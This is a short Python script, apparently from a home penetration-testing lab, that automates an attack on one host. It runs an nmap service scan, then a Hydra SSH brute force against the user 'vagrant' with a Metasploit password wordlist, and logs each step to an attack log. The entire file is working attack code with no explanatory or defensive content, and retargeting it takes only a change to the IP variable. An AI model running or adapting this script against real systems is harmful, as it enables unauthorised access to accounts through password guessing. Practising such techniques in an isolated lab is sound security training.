import subprocess
import datetime
import os

TARGET = "10.0.1.8"
LOG_FILE = os.path.expanduser("~/ethical-hacking-lab/logs/attack_log.txt")

def log(msg):
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{timestamp}] {msg}"
    print(line)
    with open(LOG_FILE, 'a') as f:
        f.write(line + "\n")

def run_nmap():
    log("=== NMAP SCAN STARTED ===")
    result = subprocess.run(
        ['nmap', '-sV', TARGET],
        capture_output=True, text=True
    )
    log("Nmap scan complete")
    log(result.stdout)

def run_hydra():
    log("=== HYDRA BRUTE FORCE STARTED ===")
    result = subprocess.run(
        ['hydra', '-l', 'vagrant', '-P',
         '/usr/share/wordlists/metasploit/unix_passwords.txt',
         f'ssh://{TARGET}', '-t', '4', '-f'],
        capture_output=True, text=True
    )
    log("Hydra finished")
    log(result.stdout)

if __name__ == "__main__":
    os.makedirs(os.path.expanduser("~/ethical-hacking-lab/logs"), exist_ok=True)
    log("=== AUTOMATED ATTACK START ===")
    run_nmap()
    run_hydra()
    log("=== ATTACK COMPLETE ===")
